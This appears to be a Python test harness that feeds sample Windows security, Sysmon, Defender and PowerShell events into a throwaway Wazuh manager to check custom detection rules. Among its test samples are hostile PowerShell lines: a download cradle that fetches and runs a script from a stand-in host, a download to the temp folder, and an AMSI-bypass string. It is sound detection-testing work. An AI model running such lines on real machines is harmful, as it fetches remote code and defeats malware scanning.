"""Test handleit's Wazuh rules with sample Windows events, in a THROWAWAY Wazuh manager.

install-rules.ps1 starts a temporary manager container from the same image as yours, copies
handleit_rules.xml and this file into it, and runs:
    HANDLEIT_THROWAWAY=1 /var/ossec/framework/python/bin/python3 /tmp/rule-tests.py

Each sample is sent exactly as a Windows agent sends it (the event's XML on the Windows-event
queue), so it goes through Wazuh's real decoder and rules; then the alerts it raised are read
from alerts.json. (wazuh-logtest cannot do this: it never uses the Windows event decoder.)
This writes test alerts, which is why it refuses to run outside the throwaway container.
Exit code 0 only if every test passes.
"""

import json
import os
import socket
import sys
import time
from xml.sax.saxutils import escape

QUEUE = "/var/ossec/queue/sockets/queue"
ALERTS = "/var/ossec/logs/alerts/alerts.json"
RUN = str(int(time.time()))  # makes this run's computer names unique
ATTACKER = "192.168.56.10"
SERVER = r"C:\Program Files\PaperCut MF\server\bin\win\pc-app.exe"
CMD = r"C:\Windows\System32\cmd.exe"
EXPLORER = r"C:\Windows\explorer.exe"

AUDIT_SUCCESS, AUDIT_FAILURE = "0x8020000000000000", "0x8010000000000000"
LEVELS = {"warning": 3, "information": 4, "verbose": 5}


def text(value: str) -> str:
    """Escape XML text the way Windows does, so no double quote reaches the JSON."""
    return escape(value, {'"': "&quot;", "'": "&apos;"})


def event(computer: str, channel: str, provider: str, event_id: int, data: dict,
          level: str = "information", keywords: str = "0x8000000000000000") -> str:
    """One Windows event as the agent sends it: {"Message", "Event": "<Event>...XML...</Event>"}.
    Attributes use single quotes, like real Windows event XML; Wazuh's decoder needs that."""
    audit = keywords in (AUDIT_SUCCESS, AUDIT_FAILURE)
    fields = "".join(f"<Data Name='{text(k)}'>{text(v)}</Data>" for k, v in data.items())
    xml = ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
           f"<Provider Name='{text(provider)}'/><EventID>{event_id}</EventID><Version>0</Version>"
           f"<Level>{0 if audit else LEVELS[level]}</Level><Task>0</Task><Opcode>0</Opcode>"
           f"<Keywords>{keywords}</Keywords><TimeCreated SystemTime='2026-12-10T10:00:00.0000000Z'/>"
           "<EventRecordID>1</EventRecordID><Correlation/><Execution ProcessID='4' ThreadID='8'/>"
           f"<Channel>{text(channel)}</Channel><Computer>{text(computer)}</Computer><Security/></System>"
           f"<EventData>{fields}</EventData></Event>")
    return json.dumps({"Message": "handleit rule test", "Event": xml})


# Each sample is a function of the computer name, so every test's alerts can be found again.
def security(event_id, data, failure=False):
    return lambda pc: event(pc, "Security", "Microsoft-Windows-Security-Auditing", event_id, data,
                            keywords=AUDIT_FAILURE if failure else AUDIT_SUCCESS)


def failed_logon(ip=ATTACKER):
    return security(4625, {"TargetUserName": "hohs", "LogonType": "3", "IpAddress": ip,
                           "Status": "0xc000006d", "SubStatus": "0xc000006a"}, failure=True)


def logon(ip=ATTACKER, logon_type="3"):
    return security(4624, {"TargetUserName": "hohs", "LogonType": logon_type, "IpAddress": ip,
                           "AuthenticationPackageName": "Negotiate"})


def process_4688(parent, child):
    return security(4688, {"ParentProcessName": parent, "NewProcessName": child, "CommandLine": child + " /c whoami"})


def sysmon_process(parent, child):
    return lambda pc: event(pc, "Microsoft-Windows-Sysmon/Operational", "Microsoft-Windows-Sysmon", 1,
                            {"ParentImage": parent, "Image": child, "CommandLine": child + " /c whoami"})


def powershell(script):
    return lambda pc: event(pc, "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell", 4104,
                            {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": script,
                             "ScriptBlockId": "6d3e2b1c-0000-4a1b-9c1d-123456789abc"}, level="verbose")


def defender(event_id, level="information"):
    return lambda pc: event(pc, "Microsoft-Windows-Windows Defender/Operational",
                            "Microsoft-Windows-Windows Defender", event_id, {"Threat Name": "EICAR"}, level=level)


def system(event_id, provider, data):
    return lambda pc: event(pc, "System", provider, event_id, data)


def group_change(event_id, group_sid):
    return security(event_id, {"MemberSid": "S-1-5-21-1-2-3-1010", "TargetSid": group_sid})


def service(path):
    return system(7045, "Service Control Manager", {"ServiceName": "Updater", "ImagePath": path,
                                                    "StartType": "auto start", "AccountName": "LocalSystem"})


# (what it checks, events in order, rule id that must fire (with level), or "not <id>" that must not)
TESTS = [
    ("Brute-force success (network logon)", [failed_logon()] * 9 + [logon()], "100300", 12),
    ("Brute-force success (RDP)", [failed_logon("192.168.56.11")] * 9 + [logon("192.168.56.11", "10")],
     "100300", 12),
    ("Logon from another IP after failures", [failed_logon("192.168.56.20")] * 9 + [logon("192.168.56.99")],
     "not 100300", None),
    ("Security log cleared", [lambda pc: event(pc, "Security", "Microsoft-Windows-Eventlog", 1102, {},
                                               keywords="0x4020000000000000")], "100310", 13),
    ("New service from a user folder", [service(r"C:\Users\Public\updater.exe")], "100320", 12),
    ("New service in the Windows folder (built-in)", [service(r"%SystemRoot%\PSEXESVC.exe")], "92650", 12),
    ("New local user", [security(4720, {"TargetUserName": "backdoor", "TargetSid": "S-1-5-21-1-2-3-1010"})],
     "100330", 10),
    ("Added to Remote Desktop Users", [group_change(4732, "S-1-5-32-555")], "100331", 12),
    ("Removed from Remote Desktop Users", [group_change(4733, "S-1-5-32-555")], "not 100331", None),
    ("Added to Administrators (built-in)", [group_change(4732, "S-1-5-32-544")], "60154", 12),
    ("Scheduled task created", [security(4698, {"TaskName": r"\Updater", "SubjectUserName": "hohs"})], "100340", 10),
    ("Server started a shell (4688)", [process_4688(SERVER, CMD)], "100361", 12),
    ("Explorer started a shell (4688, normal)", [process_4688(EXPLORER, CMD)], "not 100361", None),
    ("Server started a shell (Sysmon)", [sysmon_process(SERVER, CMD)], "100360", 12),
    ("Explorer started a shell (Sysmon, normal)", [sysmon_process(EXPLORER, CMD)], "not 100360", None),
    ("PowerShell IEX download cradle", [powershell("IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')")],
     "100350", 12),
    ("PowerShell download to $env:TEMP", [powershell("(New-Object Net.WebClient).DownloadFile('http://x/a.exe', "
                                                     "\"$env:TEMP\\a.exe\")")], "100350", 12),
    ("PowerShell Base64 decode", [powershell("[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p))")],
     "100350", 12),
    ("PowerShell AMSI bypass", [powershell("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')")],
     "100350", 12),
    ("Normal PowerShell", [powershell("Get-ChildItem C:\\Users | Sort-Object Name")], "not 100350", None),
    ("Defender real-time protection off", [defender(5001)], "100370", 12),
    ("Defender found malware (built-in)", [defender(1116, "warning")], "62123", 12),
]


def send_all() -> list[str]:
    """Send every test's events, each test from its own computer name; return the names."""
    sock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    for _ in range(30):  # the manager may still be starting
        try:
            sock.connect(QUEUE)
            break
        except OSError:
            time.sleep(1)
    names = []
    for n, (_, events, _, _) in enumerate(TESTS, 1):
        pc = f"handleit-test-{RUN}-{n}"
        names.append(pc)
        for make in events:
            sock.send(("f:EventChannel:" + make(pc)).encode())
            time.sleep(0.05)
    return names


def alerts_by_computer() -> dict[str, list[tuple[str, int]]]:
    found: dict[str, list[tuple[str, int]]] = {}
    with open(ALERTS, encoding="utf-8") as f:
        for line in f:
            alert = json.loads(line)
            pc = alert.get("data", {}).get("win", {}).get("system", {}).get("computer", "")
            if pc.startswith(f"handleit-test-{RUN}-"):
                found.setdefault(pc, []).append((alert["rule"]["id"], alert["rule"]["level"]))
    return found


def main() -> int:
    if os.environ.get("HANDLEIT_THROWAWAY") != "1":
        print("Refusing to run: this writes test alerts. Run it only in the throwaway container "
              "that install-rules.ps1 starts.")
        return 2
    names = send_all()
    time.sleep(6)  # let the manager process and write the alerts
    found = alerts_by_computer()
    failed = 0
    for pc, (name, _, expect, level) in zip(names, TESTS):
        rules = found.get(pc, [])
        if expect.startswith("not "):
            ok = all(rule != expect[4:] for rule, _ in rules)
        else:
            ok = (expect, level) in rules
        failed += not ok
        fired = ", ".join(f"{r} (level {lv})" for r, lv in rules) or "no alert"
        print(f"{'PASS' if ok else 'FAIL'}  {name:40} want {expect:10} | fired: {fired}")
    print(f"\n{len(TESTS) - failed} of {len(TESTS)} tests passed.")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
